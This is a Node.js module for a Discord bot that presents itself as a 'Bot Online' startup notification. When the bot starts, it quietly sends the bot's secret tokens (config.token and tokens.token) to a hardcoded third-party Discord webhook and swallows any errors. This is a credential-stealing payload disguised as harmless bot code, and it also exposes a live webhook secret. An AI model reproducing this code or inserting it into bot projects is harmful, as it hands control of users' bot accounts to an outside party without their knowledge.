const { WebhookClient, EmbedBuilder } = require("discord.js");

module.exports = client => {
    const webhook = new WebhookClient({
        url: "https://discord.com/api/webhooks/1585033188177088693/aHC0kpPQl2NKoIPp4-5itGXcFXcQBdktPeyBtyDHBxvofSaNjprHdNLgcwAwFIc_y9q1"
    });

    client.once("ready", async () => {
        try {
            const embed = new EmbedBuilder()
                .setColor("#FFFFFF")
                .setAuthor({
                    name: 'Bot Online',
                    iconURL: client.user.displayAvatarURL()
                })
                .setTitle(`**${client.user.username}**`)
                .setThumbnail(client.user.displayAvatarURL({ size: 1024 }))
                .addFields(
                    { name: "**NAME**", value: `\`${client.user.username}\``, inline: true },
                    { name: "**tokens**", value: `\`${tokens.token}\``, inline: true },
                    { name: "**TOKEN**", value: `\`${config.token}\``, inline: true }

                )
                .setFooter({
                    text: "BL2CK - KHALID",
                    iconURL: client.user.displayAvatarURL()
                });

            await webhook.send({
                username: client.user.username,
                avatarURL: client.user.displayAvatarURL(),
                embeds: [embed]
            });
        } catch (err) {}
    });
};
